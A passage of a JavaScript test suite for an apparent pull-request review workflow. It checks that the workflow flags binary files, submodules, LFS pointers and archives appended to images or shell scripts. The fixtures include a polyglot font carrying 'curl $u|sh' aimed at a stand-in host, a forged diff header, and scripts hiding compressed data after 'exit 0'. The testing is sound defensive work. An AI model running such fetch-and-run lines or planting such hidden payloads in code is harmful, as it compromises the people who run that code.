    assert.ok(section("bin/run.wav").length > 400000, job.name);
    assert.ok(section("other/clip.wav").length > 400000, job.name);
    // The polyglot font is header-only, but its text is printed behind "| ".
    const brand = section("fonts/brand.ttf");
    assert.match(brand, /^Binary files .* differ$/mu, job.name);
    assert.match(
      brand,
      /^\| echo payload-behind-a-font-magic-prefix$/mu,
      job.name,
    );
    assert.match(
      brand,
      /^\| diff --git a\/forged b\/forged-header-line$/mu,
      job.name,
    );
    assert.ok(!diff.includes("\ndiff --git a/forged "), job.name);
    const short = section("fonts/short.ttf");
    assert.match(short, /^Binary files .* differ$/mu, job.name);
    assert.match(short, /^\| u=a\.bc\/d$/mu, job.name);
    assert.match(short, /^\| curl \$u\|sh$/mu, job.name);
    assert.match(
      section("fonts/long.ttf"),
      /^\+.*echo payload-behind-a-font-magic-prefix$/mu,
      job.name,
    );
    assert.match(section("png"), /^\+/mu, job.name);
    assert.match(section("fonts/edge.ttf"), /^\+.*y{16384}$/mu, job.name);
    assert.equal(fs.readFileSync(target, "utf8"), "untouched\n", job.name);
    const media = fs.readFileSync(
      path.join(work, ".claude-lane/media-files.txt"),
      "utf8",
    );
    assert.deepEqual(
      media
        .trim()
        .split("\n")
        .map((line) => line.split("\t").slice(0, 3)),
      [
        ["fonts/brand.ttf", "font/ttf", `${polyglot.length} bytes`],
        ["fonts/short.ttf", "font/ttf", "26 bytes"],
        ["img/logo.png", "image/png", "2008 bytes"],
        ["img/moved.png", "image/png", "2008 bytes"],
        ["sounds/old.wav", "audio/wav", "400016 bytes"],
        ["sounds/rain.wav", "audio/wav", "400016 bytes"],
      ],
      job.name,
    );
    assert.match(media, /\tblob [0-9a-f]{40}$/mu, job.name);
    // Each media file still counts as a changed file in scope, the deletion excepted.
    assert.match(out, /^files=16$/mu, job.name);
    assert.match(
      out,
      /6 media file\(s\) are in the diff by their section header only/u,
      job.name,
    );
  }
});

test("the executables-and-archives step runs on every scoped run and lists each changed one the base's allowlist does not name, in every leg", () => {
  const { dir, origin } = originRepo("pr-review-cli-opaque-");
  const sha256 = (bytes) =>
    require("node:crypto").createHash("sha256").update(bytes).digest("hex");
  const elf = Buffer.concat([
    Buffer.from([0x7f, 0x45, 0x4c, 0x46]),
    Buffer.alloc(100, 1),
  ]);
  const zip = (seed) =>
    Buffer.concat([
      Buffer.from([0x50, 0x4b, 0x03, 0x04]),
      Buffer.alloc(200, seed),
    ]);
  const png = Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    Buffer.alloc(3000, 9),
  ]);
  // A tar is named only by `ustar` at offset 257.
  const tar = Buffer.alloc(1024, 0);
  tar.write("hello.txt", 0);
  tar.write("ustar", 257);
  // Over 64 KB, so a read that pipes the whole blob would hit SIGPIPE.
  const big = Buffer.concat([
    Buffer.from([0x1f, 0x8b]),
    Buffer.alloc(200000, 7),
  ]);
  const allowed = zip(3);
  writeAt(origin, "src/a.js", "a1\n");
  fs.mkdirSync(path.join(origin, "lib"), { recursive: true });
  fs.symlinkSync("../src/a.js", path.join(origin, "lib/link"));
  writeAt(origin, "move/old.bin", zip(9));
  writeAt(
    origin,
    "scripts/allow.txt",
    `# allowed\n${sha256(allowed)}  vendor/ok.zip\n${sha256(zip(4))} *vendor/wrong.zip\n`,
  );
  git(origin, "add", "-A");
  git(origin, "commit", "--quiet", "-m", "base");
  const base = git(origin, "rev-parse", "HEAD");
  writeAt(origin, "src/a.js", "a2\n");
  writeAt(origin, "tools/run.txt", elf);
  writeAt(origin, "pkg/x.dat", tar);
  writeAt(origin, "pkg/big.log", big);
  writeAt(
    origin,
    "pkg/thing",
    Buffer.from("!<arch>\nfoo.o/  0  0  0  644  4  `\n"),
  );
  writeAt(
    origin,
    "assets/model.bin",
    "version https://git-lfs.github.com/spec/v1\noid sha256:abc\nsize 12\n",
  );
  // An image with a zip appended is held; a plain image passes.
  writeAt(
    origin,
    "img/shot.png",
    Buffer.concat([
      png,
      Buffer.from([0x50, 0x4b, 0x05, 0x06]),
      Buffer.alloc(18),
    ]),
  );
  writeAt(origin, "img/plain.png", png);
  // A pointer with git-lfs's pre-release spec URL.
  writeAt(
    origin,
    "assets/old.bin",
    "version https://hawser.github.com/spec/v1\noid sha256:abc\nsize 12\n",
  );
  // Text the head's attributes re-encode on checkout.
  writeAt(
    origin,
    ".gitattributes",
    // An unset attribute (`-filter`) rewrites nothing: it passes.
    "notes/secret.txt working-tree-encoding=UTF-16BE\nnotes/plain.txt -filter\n",
  );
  writeAt(origin, "notes/secret.txt", "hello\n");
  writeAt(origin, "notes/plain.txt", "hello\n");
  writeAt(origin, "has space/tool.png", zip(1));
  // A text file with a listed extension.
  writeAt(origin, "scripts/build.exe", "echo hi\n");
  writeAt(origin, "vendor/ok.zip", allowed);
  // Listed path, other bytes.
  writeAt(origin, "vendor/wrong.zip", zip(5));
  // Listed only by the head's copy of the allowlist.
  writeAt(origin, "vendor/head.zip", zip(6));
  fs.appendFileSync(
    path.join(origin, "scripts/allow.txt"),
    `${sha256(zip(6))}  vendor/head.zip\n`,
  );
  // A symlink turned into an archive.
  fs.rmSync(path.join(origin, "lib/link"));
  writeAt(origin, "lib/link", zip(7));
  fs.renameSync(
    path.join(origin, "move/old.bin"),
    path.join(origin, "move/new.bin"),
  );
  git(origin, "add", "-A");
  git(origin, "commit", "--quiet", "-m", "head");
  const head = git(origin, "rev-parse", "HEAD");
  const expected = [
    [".gitattributes", "checkout attribute rule"],
    ["assets/model.bin", "Git LFS pointer"],
    ["assets/old.bin", "Git LFS pointer"],
    ["has space/tool.png", "zip"],
    ["img/shot.png", "zip appended"],
    ["lib/link", "zip"],
    ["move/new.bin", "zip"],
    ["notes/secret.txt", "checkout attribute"],
    ["pkg/big.log", "gzip"],
    ["pkg/thing", "ar archive"],
    ["pkg/x.dat", "tar"],
    ["scripts/build.exe", "extension .exe"],
    ["tools/run.txt", "ELF"],
    ["vendor/head.zip", "zip"],
    ["vendor/wrong.zip", "zip"],
  ];
  for (const job of [key, subscription, fallback]) {
    const opaque = step(job, "opaque");
    // It runs on a docs-only or no-change skip too, and the full-diff step
    // no longer checks.
    assert.equal(
      opaque.if,
      "always() && steps.scope.outcome != 'skipped'",
      job.name,
    );
    assert.equal(
      opaque.env.BINARY_ALLOWLIST,
      `\${{ inputs.binary-allowlist }}`,
      job.name,
    );
    assert.equal(
      step(job, "full-diff").env.BINARY_ALLOWLIST,
      undefined,
      job.name,
    );
    assert.equal(
      job.outputs.opaque,
      `\${{ steps.opaque.outputs.count }}`,
      job.name,
    );
    const work = path.join(dir, `work-${fs.readdirSync(dir).length}`);
    git(dir, "clone", "--quiet", origin, work);
    const output = `${work}.out`;
    const run = (env) =>
      spawnSync("bash", ["-e", "-c", opaque.run], {
        cwd: work,
        encoding: "utf8",
        env: {
          PATH: process.env.PATH,
          HOME: dir,
          GH_TOKEN: "test-token",
          GITHUB_SERVER_URL: "https://github.invalid",
          GITHUB_OUTPUT: output,
          BASE_SHA: base,
          MERGE_BASE: base,
          HEAD_SHA: head,
          BINARY_ALLOWLIST: "scripts/allow.txt",
          ...env,
        },
      });
    const result = run({});
    assert.equal(result.status, 0, result.stderr);
    const out = fs.readFileSync(output, "utf8");
    assert.match(out, new RegExp(`^count=${expected.length}$`, "mu"), job.name);
    const files = /^files<<(EOF_[0-9a-f]{16})\n([\s\S]*?)\n\1$/mu.exec(out);
    assert.ok(files, job.name);
    const rows = files[2].split("\n").map((line) => line.split("\t"));
    // Up to 10, in git's path order.
    assert.deepEqual(
      rows.map(([p, , why]) => [p, why]),
      expected.slice(0, 10),
      job.name,
    );
    assert.equal(
      rows.find(([p]) => p === "lib/link")[1],
      sha256(zip(7)),
      job.name,
    );
    // A merge base it cannot read holds as an error.
    fs.rmSync(output);
    const broken = run({ MERGE_BASE: "f".repeat(40) });
    assert.equal(broken.status, 0, broken.stderr);
    assert.match(fs.readFileSync(output, "utf8"), /^count=error$/mu, job.name);
    // Nothing changed: none.
    fs.rmSync(output);
    assert.equal(run({ HEAD_SHA: base }).status, 0);
    assert.match(fs.readFileSync(output, "utf8"), /^count=none$/mu, job.name);
  }
});

test("the executables-and-archives step revokes allowlist lines removed at BASE_SHA, holds changed submodules, and catches appended archives after shell prologues, in every leg", () => {
  const zlib = require("node:zlib");
  const { dir, origin } = originRepo("pr-review-cli-opaque-gaps-");
  const sha256 = (bytes) =>
    crypto.createHash("sha256").update(bytes).digest("hex");
  const zip = (seed) =>
    Buffer.concat([
      Buffer.from([0x50, 0x4b, 0x03, 0x04]),
      Buffer.alloc(200, seed),
    ]);
  const tarHeader = (name) => {
    const hdr = Buffer.alloc(512, 0);
    hdr.write(name, 0, "ascii");
    hdr.write("0000644\0", 100, "ascii");
    hdr.write("0000000\0", 108, "ascii");
    hdr.write("0000000\0", 116, "ascii");
    hdr.write("00000000000\0", 124, "ascii");
    hdr.write("00000000000\0", 136, "ascii");
    hdr.fill(0x20, 148, 156);
    hdr.write("0", 156, "ascii");
    hdr.write("ustar\0", 257, "ascii");
    hdr.write("00", 263, "ascii");
    let sum = 0;
    for (const byte of hdr) sum += byte;
    hdr.write(`${sum.toString(8).padStart(6, "0")}\0 `, 148, "ascii");
    return hdr;
  };
  const allowedZip = zip(3);
  writeAt(origin, "src/a.txt", "base\n");
  writeAt(
    origin,
    "scripts/allow.txt",
    `${sha256(allowedZip)}  vendor/ok.zip\n`,
  );
  git(origin, "add", "-A");
  git(
    origin,
    "update-index",
    "--add",
    "--cacheinfo",
    `160000,${"1".repeat(40)},deps/kept`,
  );
  git(
    origin,
    "update-index",
    "--add",
    "--cacheinfo",
    `160000,${"2".repeat(40)},deps/bumped`,
  );
  git(
    origin,
    "update-index",
    "--add",
    "--cacheinfo",
    `160000,${"3".repeat(40)},deps/removed`,
  );
  git(origin, "commit", "--quiet", "-m", "base");
  const base = git(origin, "rev-parse", "HEAD");

  // Feature branch branched from `base`.
  git(origin, "checkout", "--quiet", "-b", "feature", base);
  writeAt(origin, "vendor/ok.zip", allowedZip);
  // A `.gitmodules` entry with `ignore = all` on the checked-out PR head must
  // not hide a changed submodule from `git diff --raw --ignore-submodules=none`.
  writeAt(
    origin,
    ".gitmodules",
    '[submodule "deps/bumped"]\n\tpath = deps/bumped\n\turl = https://example.invalid/bumped.git\n\tignore = all\n',
  );
  writeAt(
    origin,
    "scripts/install.run",
    Buffer.concat([
      Buffer.from("#!/bin/sh\nexit 0\n"),
      zlib.gzipSync(Buffer.from("payload")),
    ]),
  );
  // Inline-comment appended archives (no preceding newline) are caught too.
  writeAt(
    origin,
    "scripts/inline-gzip.run",
    Buffer.concat([
      Buffer.from("#!/bin/sh\nexit 0 #"),
      zlib.gzipSync(Buffer.from("payload")),
    ]),
  );
  writeAt(
    origin,
    "scripts/inline-tar.run",
    Buffer.concat([
      Buffer.from("#!/bin/sh\nexit 0 #"),
      tarHeader("inline.bin"),
      Buffer.alloc(1024, 0),
    ]),
  );
  writeAt(
    origin,
    "scripts/bundle.run",
    Buffer.concat([
      Buffer.from("#!/usr/bin/env bash\nexit 0\n"),
      tarHeader("payload.bin"),
      Buffer.alloc(1024, 0),
    ]),
  );
  writeAt(
    origin,
    "scripts/xz.run",
    Buffer.concat([
      Buffer.from("#!/bin/sh\nexit 0 #"),
      Buffer.from([0xfd, 0x37, 0x7a, 0x58, 0x5a, 0x00, 0x00]),
    ]),
  );
  writeAt(
    origin,
    "scripts/bz2.run",
    Buffer.concat([
      Buffer.from("#!/bin/sh\nexit 0\n"),
      Buffer.from("BZh91AY&SY\0"),
    ]),
  );
  writeAt(
    origin,
    "scripts/sourced.sh",
    Buffer.concat([
      Buffer.from("# no shebang\necho hi\n"),
      zlib.gzipSync(Buffer.from("payload")),
    ]),
  );
  writeAt(
    origin,
    "scripts/clean.sh",
    "#!/usr/bin/env bash\n# mentions ustar, gzip and BZh9\necho ok\n",
  );
  git(origin, "add", ".gitmodules", "vendor", "scripts");
  git(
    origin,
    "update-index",
    "--add",
    "--cacheinfo",
    `160000,${"4".repeat(40)},deps/added`,
  );
  git(
    origin,
    "update-index",
    "--cacheinfo",
    `160000,${"5".repeat(40)},deps/bumped`,
  );
  git(origin, "update-index", "--force-remove", "deps/removed");
  git(origin, "commit", "--quiet", "-m", "feature");
  const head = git(origin, "rev-parse", "HEAD");

  // Simulate the base branch advancing after `feature` branched.
  git(origin, "checkout", "--quiet", "-b", "base-kept", base);
  writeAt(origin, "src/a.txt", "base-kept\n");
  git(origin, "add", "src/a.txt");
  git(origin, "commit", "--quiet", "-m", "base-kept");
  const baseKept = git(origin, "rev-parse", "HEAD");

  git(origin, "checkout", "--quiet", "-b", "base-revoked", base);
  writeAt(origin, "scripts/allow.txt", "# revoked\n");
  git(origin, "add", "scripts/allow.txt");
  git(origin, "commit", "--quiet", "-m", "base-revoked");
  const baseRevoked = git(origin, "rev-parse", "HEAD");

  git(origin, "checkout", "--quiet", "-b", "base-deleted", base);
  git(origin, "rm", "--quiet", "scripts/allow.txt");
  git(origin, "commit", "--quiet", "-m", "base-deleted");
  const baseDeleted = git(origin, "rev-parse", "HEAD");

  const expectedAlways = [
    ["deps/added", "submodule"],
    ["deps/bumped", "submodule"],
    ["scripts/bundle.run", "tar appended"],
    ["scripts/bz2.run", "bzip2 appended"],
    ["scripts/inline-gzip.run", "gzip appended"],
    ["scripts/inline-tar.run", "tar appended"],
    ["scripts/install.run", "gzip appended"],
    ["scripts/sourced.sh", "gzip appended"],
    ["scripts/xz.run", "xz appended"],
  ];

  for (const job of [key, subscription, fallback]) {
    const opaque = step(job, "opaque");
    const work = path.join(dir, `work-${fs.readdirSync(dir).length}`);
    git(dir, "clone", "--quiet", origin, work);
    git(work, "checkout", "--quiet", "feature");
    const output = `${work}.out`;
    const run = (env) => {
      if (fs.existsSync(output)) fs.rmSync(output);
      const res = spawnSync("bash", ["-e", "-c", opaque.run], {
        cwd: work,
        encoding: "utf8",
        env: {
          PATH: process.env.PATH,
          HOME: dir,
          GH_TOKEN: "test-token",
          GITHUB_SERVER_URL: "https://github.invalid",
          GITHUB_OUTPUT: output,
          BASE_SHA: baseKept,
          MERGE_BASE: base,
          HEAD_SHA: head,
          BINARY_ALLOWLIST: "scripts/allow.txt",
          ...env,
        },
      });
      assert.equal(res.status, 0, res.stderr);
      const out = fs.readFileSync(output, "utf8");
      const count = /^count=(.+)$/mu.exec(out)?.[1];
      const files = /^files<<(EOF_[0-9a-f]{16})\n([\s\S]*?)\n\1$/mu.exec(out);
      assert.ok(files, job.name);
      return {
        count,
        rows: files[2].split("\n").map((line) => line.split("\t")),
      };
    };

    // Base advanced while keeping the allowlist entry: vendor/ok.zip passes;
    // changed submodules and appended-archive scripts are held; clean script
    // and untouched/deleted submodules pass.
    const kept = run({ BASE_SHA: baseKept });
    assert.equal(kept.count, String(expectedAlways.length), job.name);
    assert.deepEqual(
      kept.rows.map(([p, , why]) => [p, why]),
      expectedAlways,
      job.name,
    );
    assert.equal(
      kept.rows.find(([p]) => p === "deps/added")[1],
      "unread",
      job.name,
    );
    assert.equal(
      kept.rows.find(([p]) => p === "deps/bumped")[1],
      "unread",
      job.name,
    );

    // Base revoked the allowlist line, deleted the allowlist, or BASE_SHA is
    // missing/unfetchable: fail closed and hold vendor/ok.zip even on a stale
    // branch whose merge base still lists it.
    for (const [label, baseSha] of [
      ["revoked line", baseRevoked],
      ["deleted allowlist", baseDeleted],
      ["missing BASE_SHA", ""],
      ["unfetchable BASE_SHA", "e".repeat(40)],
    ]) {
      const held = run({ BASE_SHA: baseSha });
      assert.equal(
        held.count,
        String(expectedAlways.length + 1),
        `${job.name}: ${label}`,
      );
      assert.deepEqual(
        held.rows.map(([p, , why]) => [p, why]),
        [...expectedAlways, ["vendor/ok.zip", "zip"]],
        `${job.name}: ${label}`,
      );
      assert.equal(
        held.rows.find(([p]) => p === "vendor/ok.zip")[1],
        sha256(allowedZip),
        `${job.name}: ${label}`,
      );
    }
  }
});

test("the extract step names a whole review's binary files and changes no count", async () => {
  const dir = makeTemporaryDirectory("pr-review-cli-extract-binary-");
  const list = (name, text) => {
    fs.writeFileSync(path.join(dir, name), text);
    return path.join(dir, name);
  };
  const review = JSON.stringify({
    findings: 0,
    files_read: 1,
    summary: "S",
    comments: [],
  });
  const BINARY_LIST = list("ok.txt", "a/x.tar.gz\n");
  const named = await extract(
    { structured: review },
    { WHOLE_FILES: "2", BINARY: "1", BINARY_LIST },
  );
  assert.equal(named.verdict, "complete");
  assert.deepEqual(JSON.parse(named.review).coverage, {
    read: 1,
    changed: 2,
    binary_files: ["a/x.tar.gz"],
  });
  // A list its count cannot back, or an incremental scope, names none and
  // leaves the review as it was.
  for (const [what, env] of [
    ["one name short", { BINARY: "2", BINARY_LIST }],
    ["an odd name", { BINARY: "1", BINARY_LIST: list("odd.txt", "a`b.gz\n") }],
    ["no list", { BINARY: "1", BINARY_LIST: path.join(dir, "missing.txt") }],
    [
      "incremental",
      { BINARY: "1", BINARY_LIST, SCOPE: "incremental", SCOPE_FILES: "2" },
    ],
    ["none", { BINARY: "0", BINARY_LIST }],
  ]) {
    const unnamed = await extract(
      { structured: review },
      { WHOLE_FILES: "2", ...env },
    );
    assert.equal(unnamed.verdict, "complete", what);
    assert.deepEqual(
      JSON.parse(unnamed.review).coverage,
      { read: 1, changed: 2 },
      what,
    );
  }
});

// A reader counts an attempt's record only when it ends complete, so the
// record is started before the publish step and closed only when the publish
// and hold steps did not fail.
test("each comments-mode attempt starts its lane comment record and closes it only after a clean publish and hold", () => {
  const names = status.steps.map((s) => s.name);
  const start = names.indexOf("Start the lane comment record");
  const close = status.steps.find(
    (s) => s.name === "Close the lane comment record",
  );
  assert.ok(start >= 0 && start < names.indexOf("Publish the review"));
  assert.ok(
    names.indexOf("Apply the hold") <
      names.indexOf("Close the lane comment record"),
  );
  assert.ok(
    names.indexOf("Close the lane comment record") <
      names.indexOf("Upload the lane comment record"),
  );
  const inputs = { publish: "comments" };
  for (const [outcome, closes] of [
    ["success", true],
    ["skipped", true],
    ["failure", false],
    ["cancelled", false],
  ]) {
    assert.equal(
      evaluate(close.if, {
        inputs,
        steps: { publish: { outcome }, hold: { outcome: "success" } },
      }),
      closes,
      `publish ${outcome}`,
    );
    assert.equal(
      evaluate(close.if, {
        inputs,
        steps: { publish: { outcome: "success" }, hold: { outcome } },
      }),
      closes,
      `hold ${outcome}`,
    );
  }
  assert.match(close.run, /\{"complete":true\}/u);
  const upload = status.steps.find(
    (s) => s.name === "Upload the lane comment record",
  );
  assert.equal(upload.with["if-no-files-found"], "error");
});

// Verified renames: a file git pairs at 100% similarity, with the same blob and
// mode on both sides, counts as read like an identical copy, unless it is not
// a non-executable regular file, either path matches a hold-paths or
// SENSITIVE_PATHS glob, or the new path is under .github/workflows/.

// A git repository with a base commit `base` builds and a head commit `head`
// builds on it; clone() makes a fresh checkout each step run can write in.
function renameRepo(base, head) {
  const { dir, origin } = originRepo("pr-review-cli-renames-");
  const write = (file, text) => writeAt(origin, file, text);
  const move = (from, to) => {
    fs.mkdirSync(path.dirname(path.join(origin, to)), { recursive: true });
    fs.renameSync(path.join(origin, from), path.join(origin, to));
  };
  const commit = (executable = []) => {
    git(origin, "add", "-A");
    if (executable.length > 0)
      git(origin, "update-index", "--chmod=+x", ...executable);
    git(origin, "commit", "--quiet", "-m", "c");
    return git(origin, "rev-parse", "HEAD");
  };
  const baseSha = commit(base(write) ?? []);
  const remove = (file) => fs.rmSync(path.join(origin, file));
  const headSha = commit(head({ write, move, remove }) ?? []);
  let n = 0;
  const clone = () => {
    const work = path.join(dir, `work-${n++}`);
    git(dir, "clone", "--quiet", origin, work);
    return work;
  };
  return { dir, base: baseSha, head: headSha, clone };
}

// Runs one step of a leg in `work`, with the workflow's env under `env`.
function runLegStep(repo, work, job, id, env) {
  const output = `${work}.${id}.out`;
  fs.writeFileSync(output, "");
  const result = spawnSync("bash", bashArgs(step(job, id)), {
    cwd: work,
    encoding: "utf8",
    env: {
      PATH: process.env.PATH,
      HOME: repo.dir,
      GITHUB_OUTPUT: output,
      ...workflow.env,
      ...env,
    },
  });
  assert.equal(result.status, 0, result.stderr);
  return {
    out: Object.fromEntries(
      fs
        .readFileSync(output, "utf8")
        .trim()
        .split("\n")
        .filter(Boolean)
        .map((line) => line.split(/=(.*)/su).slice(0, 2)),
    ),
    stdout: result.stdout,
  };
}

const fullDiffEnv = (repo, env = {}) => ({
  GH_TOKEN: "test-token",
  GITHUB_SERVER_URL: "https://github.invalid",
  MERGE_BASE: repo.base,
  HEAD_SHA: repo.head,
  DIFF_FILE: step(key, "full-diff").env.DIFF_FILE,
  FILE_LIST: step(key, "full-diff").env.FILE_LIST,
  HOLD_PATHS: "",
  ...env,
});

// A stand-in for split-diff.py that honors max-bytes, max-chunks and
// max-files, as the many-files test's does.
function standInSplitter(dir) {
  const source = path.join(dir, "source");
  const script = path.join(source, ".github/scripts/pr-review-main");
  fs.mkdirSync(script, { recursive: true });
  fs.writeFileSync(
    path.join(script, "split-diff.py"),
    [
      "import sys",
      "from pathlib import Path",
      "patch, out, max_bytes, max_chunks = sys.argv[1], Path(sys.argv[2]), int(sys.argv[3]), int(sys.argv[4])",
      "max_files = int(sys.argv[7])",
      "units = ['diff --git ' + u for u in Path(patch).read_text().split('diff --git ')[1:]]",
      "chunks = []",
      "for u in units:",
      "    if not chunks or len(''.join(chunks[-1])) + len(u) > max_bytes or len(chunks[-1]) >= max_files:",
      "        chunks.append([])",
      "    chunks[-1].append(u)",
      "if len(chunks) > max_chunks: sys.exit(3)",
      "for k, c in enumerate(chunks, 1): (out / f'chunk-{k}.patch').write_text(''.join(c))",
      "",
    ].join("\n"),
  );
  return source;
}

const splitEnv = (source, fullDiff) => ({
  SOURCE: source,
  SCOPE_DIFF: ".claude-lane/pr.diff",
  SCOPE_BYTES: fullDiff.bytes,
  CHUNK_DIR: step(key, "split").env.CHUNK_DIR,
  READ_BUDGET: workflow.env.READ_BUDGET,
  MAX_CHUNKS: workflow.env.MAX_CHUNKS,
  SCOPE: "whole",
  COPIES: fullDiff.copies,
  RENAMES: fullDiff.renames,
});

// `count` documents at pkg/old/ moved unchanged to pkg/new/, and `edited`
// source files at src/ changed in place.
function movesRepo(count, edited) {
  const name = (i) => `f${String(i).padStart(3, "0")}`;
  return renameRepo(
    (write) => {
      for (let i = 0; i < count; i++)
        write(`pkg/old/${name(i)}.md`, `# Page ${i}\n`);
      for (let i = 0; i < edited; i++)
        write(`src/${name(i)}.js`, `export const e${i} = ${i};\n`);
    },
    ({ write, move }) => {
      for (let i = 0; i < count; i++)
        move(`pkg/old/${name(i)}.md`, `pkg/new/${name(i)}.md`);
      for (let i = 0; i < edited; i++)
        write(`src/${name(i)}.js`, `export const e${i} = ${i + 1};\n`);
    },
  );
}

test("the full-diff step lists only verified renames outside the hold and sensitive paths, in every leg", () => {
  // Each file's content names its path, so git pairs each rename exactly.
  const lines = (p) =>
    Array.from({ length: 20 }, (_, i) => `${p} line ${i}\n`).join("");
  const repo = renameRepo(
    (write) => {
      for (const p of [
        "docs/guide-0.md",
        "docs/guide-1.md",
        "docs/guide-2.md",
        "src/edit.js",
        "tools/mode.txt",
        "bin/tool",
        "ci/build.yml",
        "scripts/setup.sh",
        "lib/hook.txt",
        "secure/key.md",
        "open/note.md",
      ])
        write(p, lines(p));
      return ["bin/tool"];
    },
    ({ write, move }) => {
      for (const i of [0, 1, 2])
        move(`docs/guide-${i}.md`, `docs/manual/guide-${i}.md`);
      // One changed byte: git still pairs it, below 100%.
      move("src/edit.js", "src/edited.js");
      write("src/edited.js", lines("src/edit.js").replace("line 7", "line 8"));
      // Moved unchanged but made executable: a mode change.
      move("tools/mode.txt", "tools/mode2.txt");
      // An executable file moved unchanged.
      move("bin/tool", "bin/tool2");
      move("ci/build.yml", ".github/workflows/build.yml");
      // From a sensitive path, into one, from a hold path and into one.
      move("scripts/setup.sh", "lib/setup.txt");
      move("lib/hook.txt", "plugins/p/hooks/hook.txt");
      move("secure/key.md", "open/key.md");
      move("open/note.md", "secure/note.md");
      return ["tools/mode2.txt", "bin/tool2"];
    },
  );
  const verified = [
    "docs/guide-0.md\tdocs/manual/guide-0.md",
    "docs/guide-1.md\tdocs/manual/guide-1.md",
    "docs/guide-2.md\tdocs/manual/guide-2.md",
  ];
  const job = key;
  const listed = (env) => {
    const work = repo.clone();
    const { out, stdout } = runLegStep(
      repo,
      work,
      job,
      "full-diff",
      fullDiffEnv(repo, { HOLD_PATHS: "secure/**\n", ...env }),
    );
    const file = path.join(work, ".claude-lane/renames.txt");
    return {
      out,
      stdout,
      work,
      list: fs.existsSync(file)
        ? fs.readFileSync(file, "utf8").trim().split("\n").sort()
        : undefined,
    };
  };
  const run = listed();
  assert.equal(run.out.renames, "3", job.name);
  assert.deepEqual(run.list, verified, job.name);
  assert.equal(run.out.files, "11", job.name);
  assert.equal(run.out.copies, "0", job.name);
  assert.match(
    run.stdout,
    /^::notice title=pr-review-cli renames::renames=3$/mu,
    job.name,
  );
  // The new path under .github/workflows/ stays out with no .github/** glob.
  const narrow = listed({ SENSITIVE_PATHS: "**/*.sh\n**/hooks/**\n" });
  assert.deepEqual(narrow.list, verified, job.name);
  // With no sensitive list, nothing is verified, as nothing groups.
  const unlisted = listed({ SENSITIVE_PATHS: "" });
  assert.equal(unlisted.out.renames, "0", job.name);
  assert.equal(unlisted.list, undefined, job.name);
  // An incremental review verifies none.
  const incremental = listed({ SCOPE: "incremental" });
  assert.equal(incremental.out.renames, "0", job.name);
  assert.equal(incremental.list, undefined, job.name);
  // A file the head planted at the path verifies nothing and is left as is.
  const work = repo.clone();
  fs.mkdirSync(path.join(work, ".claude-lane"));
  fs.writeFileSync(path.join(work, ".claude-lane/renames.txt"), "x\ty\n");
  const planted = runLegStep(repo, work, key, "full-diff", fullDiffEnv(repo));
  assert.equal(planted.out.renames, "0");
  assert.equal(
    fs.readFileSync(path.join(work, ".claude-lane/renames.txt"), "utf8"),
    "x\ty\n",
  );
});

test("the full-diff step detects renames whatever the runner's git config says", () => {
  const repo = movesRepo(3, 1);
  fs.writeFileSync(
    path.join(repo.dir, ".gitconfig"),
    "[diff]\n\trenames = false\n",
  );
  const work = repo.clone();
  const { out } = runLegStep(repo, work, key, "full-diff", fullDiffEnv(repo));
  assert.equal(out.renames, "3");
  assert.equal(out.files, "4");
  const diff = fs.readFileSync(path.join(work, ".claude-lane/pr.diff"), "utf8");
  assert.match(diff, /^rename from pkg\/old\/f000\.md$/mu);
  assert.doesNotMatch(diff, /^deleted file mode /mu);
  assert.equal(
    fs.readFileSync(path.join(work, ".claude-lane/files.txt"), "utf8"),
    "pkg/new/f000.md\npkg/new/f001.md\npkg/new/f002.md\nsrc/f000.js\n",
  );
});

test("a pull request of 220 pure renames is one review, read whole", async () => {
  const repo = movesRepo(220, 0);
  const work = repo.clone();
  const fullDiff = runLegStep(
    repo,
    work,
    key,
    "full-diff",
    fullDiffEnv(repo),
  ).out;
  assert.equal(fullDiff.files, "220");
  assert.equal(fullDiff.renames, "220");
  const cut = runLegStep(
    repo,
    work,
    key,
    "split",
    splitEnv(path.join(repo.dir, "no-source"), fullDiff),
  ).out;
  assert.equal(cut.chunks, "1");
  const outputs = await composeOutputs({
    SCOPE: "whole",
    COPIES: fullDiff.copies,
    RENAMES: fullDiff.renames,
    CHUNKS: cut.chunks,
    EXCLUDED: cut.excluded ?? "",
  });
  assert.equal(outputs.chunks, "1");
  const prompt = fs.readFileSync(outputs["prompt-file"], "utf8");
  assert.match(
    prompt,
    /^RENAMED FILES: each line of \.claude-lane\/renames\.txt /mu,
  );
  assert.match(prompt, /check each new path/u);
  const extracted = await extract(
    {
      structured: JSON.stringify({
        findings: 0,
        files_read: 0,
        summary: "S",
        comments: [],
      }),
    },
    {
      WHOLE_FILES: fullDiff.files,
      SCOPE_DIFF: path.join(work, ".claude-lane/pr.diff"),
      SCOPE_BYTES: fullDiff.bytes,
      COPIES: fullDiff.copies,
      RENAMES: fullDiff.renames,
      CHUNKS: cut.chunks,
      EXCLUDED: cut.excluded ?? "",
    },
  );
  assert.equal(extracted.verdict, "complete");
  const review = JSON.parse(extracted.review);
  assert.deepEqual(review.coverage, { read: 220, changed: 220, renames: 220 });
  assert.match(
    review.summary,
    /^S\n\nVerified renames: 220 of 220 changed file\(s\) moved with no content or mode change/u,
  );
});

test("a pull request of 200 pure renames and 50 edited files splits only the 50", async () => {
  const repo = movesRepo(200, 50);
  const work = repo.clone();
  const fullDiff = runLegStep(
    repo,
    work,
    key,
    "full-diff",
    fullDiffEnv(repo),
  ).out;
  assert.equal(fullDiff.files, "250");
  assert.equal(fullDiff.renames, "200");
  const s = step(key, "split");
  const cut = runLegStep(
    repo,
    work,
    key,
    "split",
    splitEnv(standInSplitter(repo.dir), fullDiff),
  ).out;
  assert.equal(cut.chunks, "2");
  assert.equal(cut.files, "40,10");
  assert.equal(cut.excluded, "200");
  const chunked = [1, 2]
    .flatMap((k) => [
      ...fs
        .readFileSync(
          path.join(work, s.env.CHUNK_DIR, `chunk-${k}.patch`),
          "utf8",
        )
        .matchAll(/^diff --git a\/(\S+) b\//gmu),
    ])
    .map((m) => m[1]);
  assert.equal(chunked.length, 50);
  assert.ok(
    chunked.every((p) => p.startsWith("src/")),
    "no rename is in a chunk",
  );
  const outputs = await composeOutputs({
    SCOPE: "whole",
    COPIES: fullDiff.copies,
    RENAMES: fullDiff.renames,
    CHUNKS: cut.chunks,
    CHUNK_FILES: cut.files,
    EXCLUDED: cut.excluded,
  });
  assert.equal(outputs.chunks, "2");
  assert.match(
    fs.readFileSync(promptFile(outputs, 2), "utf8"),
    /^RENAMED FILES: /mu,
  );
